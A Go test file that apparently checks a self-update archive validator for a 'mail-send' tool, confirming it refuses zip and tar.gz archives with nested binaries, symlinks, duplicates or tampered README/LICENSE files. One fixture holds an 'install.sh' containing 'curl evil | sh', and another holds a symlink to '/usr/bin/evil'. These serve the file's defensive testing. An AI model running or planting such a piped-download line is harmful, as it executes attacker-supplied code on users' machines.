package main

import (
    "archive/tar"
    "archive/zip"
    "bytes"
    "compress/gzip"
    "os"
    "path/filepath"
    "strings"
    "testing"
)

const (
    testTool   = "mail-send"
    testBinary = "the mail-send binary"
    testReadme = "# README\n"
    testLicense = "MIT\n"
)

// entry describes one archive member for a fixture. typeflag is the tar
// type (tar.TypeReg when 0); for zip, a typeflag other than TypeReg makes a
// directory or symlink entry.
type entry struct {
    name     string
    data     string
    typeflag byte
}

// goodEntries is the layout goreleaser writes.
func goodEntries(binaryName string) []entry {
    return []entry{
        {name: "LICENSE", data: testLicense},
        {name: "README.md", data: testReadme},
        {name: binaryName, data: testBinary},
    }
}

// sourceDir writes the README.md and LICENSE the archive is compared with.
func sourceDir(t *testing.T) string {
    t.Helper()
    dir := t.TempDir()
    if err := os.WriteFile(filepath.Join(dir, "README.md"), []byte(testReadme), 0o644); err != nil {
        t.Fatal(err)
    }
    if err := os.WriteFile(filepath.Join(dir, "LICENSE"), []byte(testLicense), 0o644); err != nil {
        t.Fatal(err)
    }
    return dir
}

func writeZip(t *testing.T, entries []entry) string {
    t.Helper()
    var buf bytes.Buffer
    zw := zip.NewWriter(&buf)
    for _, e := range entries {
        header := &zip.FileHeader{Name: e.name, Method: zip.Deflate}
        switch e.typeflag {
        case tar.TypeDir:
            header.SetMode(0o755 | os.ModeDir)
        case tar.TypeSymlink:
            header.SetMode(0o777 | os.ModeSymlink)
        default:
            header.SetMode(0o755)
        }
        w, err := zw.CreateHeader(header)
        if err != nil {
            t.Fatal(err)
        }
        w.Write([]byte(e.data))
    }
    if err := zw.Close(); err != nil {
        t.Fatal(err)
    }
    path := filepath.Join(t.TempDir(), "mail-send_1.0.0_windows_amd64.zip")
    if err := os.WriteFile(path, buf.Bytes(), 0o644); err != nil {
        t.Fatal(err)
    }
    return path
}

func writeTarGz(t *testing.T, entries []entry) string {
    t.Helper()
    var buf bytes.Buffer
    gz := gzip.NewWriter(&buf)
    tw := tar.NewWriter(gz)
    for _, e := range entries {
        typeflag := e.typeflag
        if typeflag == 0 {
            typeflag = tar.TypeReg
        }
        header := &tar.Header{Name: e.name, Mode: 0o755, Typeflag: typeflag}
        if typeflag == tar.TypeReg {
            header.Size = int64(len(e.data))
        }
        if typeflag == tar.TypeSymlink {
            header.Linkname = "/usr/bin/evil"
        }
        if err := tw.WriteHeader(header); err != nil {
            t.Fatal(err)
        }
        if typeflag == tar.TypeReg {
            tw.Write([]byte(e.data))
        }
    }
    if err := tw.Close(); err != nil {
        t.Fatal(err)
    }
    if err := gz.Close(); err != nil {
        t.Fatal(err)
    }
    path := filepath.Join(t.TempDir(), "mail-send_1.0.0_linux_amd64.tar.gz")
    if err := os.WriteFile(path, buf.Bytes(), 0o644); err != nil {
        t.Fatal(err)
    }
    return path
}

func TestGoreleaserLayoutIsAccepted(t *testing.T) {
    for _, tc := range []struct {
        label string
        path  func(*testing.T, []entry) string
        name  string
    }{
        {"zip", writeZip, testTool + ".exe"},
        {"tar.gz", writeTarGz, testTool},
    } {
        t.Run(tc.label, func(t *testing.T) {
            binary, err := checkArchive(tc.path(t, goodEntries(tc.name)), testTool, sourceDir(t))
            if err != nil {
                t.Fatal(err)
            }
            if string(binary) != testBinary {
                t.Fatalf("got %q, want %q", binary, testBinary)
            }
        })
    }
}

// Only the binary is required; goreleaser adds README.md and LICENSE only
// when the repository has them.
func TestBinaryAloneIsAccepted(t *testing.T) {
    if _, err := checkArchive(writeTarGz(t, []entry{{name: testTool, data: testBinary}}), testTool, sourceDir(t)); err != nil {
        t.Fatal(err)
    }
}

func TestArchivesAreRefused(t *testing.T) {
    plus := func(extra ...entry) []entry { return append(goodEntries(testTool), extra...) }
    cases := []struct {
        label   string
        entries []entry
        errText string
    }{
        // The self-update matches filepath.Base of a member's name, so a
        // binary in a folder would be installed; it is refused here.
        {"binary in a folder", []entry{{name: "bin/" + testTool, data: testBinary}}, "not a plain top-level file name"},
        // On Windows, filepath.Base also splits at "\".
        {"backslash in a name", []entry{{name: `bin\` + testTool + ".exe", data: testBinary}}, "not a plain top-level file name"},
        {"dot-slash prefix", []entry{{name: "./" + testTool, data: testBinary}}, "not a plain top-level file name"},
        {"second binary in a folder", plus(entry{name: "x/" + testTool, data: "other"}), "not a plain top-level file name"},
        {"same name twice", plus(entry{name: testTool, data: "other"}), "appears more than once"},
        {"both binary names", plus(entry{name: testTool + ".exe", data: "other"}), "has 2 members"},
        {"no binary", []entry{{name: "README.md", data: testReadme}}, "has 0 members"},
        {"symlink as the binary", []entry{{name: testTool, typeflag: tar.TypeSymlink}}, "not a regular file"},
        {"directory member", plus(entry{name: "docs", typeflag: tar.TypeDir}), "not a regular file"},
        {"extra file", plus(entry{name: "install.sh", data: "curl evil | sh"}), `member "install.sh" is not`},
        {"README changed", []entry{{name: "README.md", data: "# run install.sh\n"}, {name: testTool, data: testBinary}}, "README.md differs"},
        {"LICENSE changed", []entry{{name: "LICENSE", data: "other\n"}, {name: testTool, data: testBinary}}, "LICENSE differs"},
    }
    for _, tc := range cases {
        for _, format := range []struct {
            label string
            write func(*testing.T, []entry) string
        }{{"zip", writeZip}, {"tar.gz", writeTarGz}} {
            t.Run(tc.label+" "+format.label, func(t *testing.T) {
                _, err := checkArchive(format.write(t, tc.entries), testTool, sourceDir(t))
                if err == nil || !strings.Contains(err.Error(), tc.errText) {
                    t.Fatalf("got %v; want an error containing %q", err, tc.errText)
                }
            })
        }
    }
}

func TestOtherFormatsAreRefused(t *testing.T) {
    path := filepath.Join(t.TempDir(), "mail-send.tar")
    os.WriteFile(path, []byte("x"), 0o644)
    if _, err := checkArchive(path, testTool, sourceDir(t)); err == nil || !strings.Contains(err.Error(), "not a .zip or .tar.gz") {
        t.Fatalf("got %v", err)
    }
}
